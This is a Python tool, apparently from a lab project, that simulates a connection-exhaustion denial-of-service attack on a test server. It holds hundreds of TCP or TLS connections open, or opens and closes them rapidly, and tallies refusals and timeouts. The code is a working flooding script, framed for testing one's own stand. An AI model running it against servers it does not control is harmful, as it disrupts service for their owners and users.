#!/usr/bin/env python3
"""Імітація DoS вичерпанням з'єднань (лише для власного тестового стенда!).

Відкриває N TCP-з'єднань (за --tls – з повним TLS-рукостисканням) і утримує їх --hold секунд.
    python tools/conn_flood.py --host srv --port 8000 --n 300 --hold 25
"""
import argparse, os, socket, ssl, time
from collections import Counter


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="srv")
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--n", type=int, default=300)
    ap.add_argument("--hold", type=float, default=25)
    ap.add_argument("--tls", action="store_true")
    ap.add_argument("--churn", action="store_true", help="відкривати й одразу закривати (швидкість нових з'єднань)")
    ap.add_argument("--timeout", type=float, default=1.0)
    ap.add_argument("--ca", default=os.environ.get("SNA_CA", "server/certs/ca.crt"))
    a = ap.parse_args()
    ctx = ssl.create_default_context(cafile=a.ca) if a.tls else None
    socks, res = [], Counter()
    t0 = time.perf_counter()
    for _ in range(a.n):
        try:
            s = socket.create_connection((a.host, a.port), timeout=a.timeout)
            if ctx:
                s = ctx.wrap_socket(s, server_hostname=a.host)
            res["відкрито"] += 1
            if a.churn:
                s.close()
            else:
                socks.append(s)
        except ConnectionRefusedError:
            res["відхилено (RST)"] += 1
        except (socket.timeout, TimeoutError):
            res["тайм-аут (SYN відкинуто)"] += 1
        except OSError as e:
            res[type(e).__name__] += 1
    dt = time.perf_counter() - t0
    print(f"Атака на {a.host}:{a.port}: {a.n} спроб за {dt:.1f} с → " + ", ".join(f"{k}: {v}" for k, v in res.items()))
    print(f"Швидкість: {a.n / dt:.0f} спроб/с")
    if a.churn:
        return
    print(f"Утримую {len(socks)} з'єднань {a.hold:g} с …", flush=True)
    time.sleep(a.hold)
    for s in socks:
        s.close()
    print("З'єднання закрито")


if __name__ == "__main__":
    main()
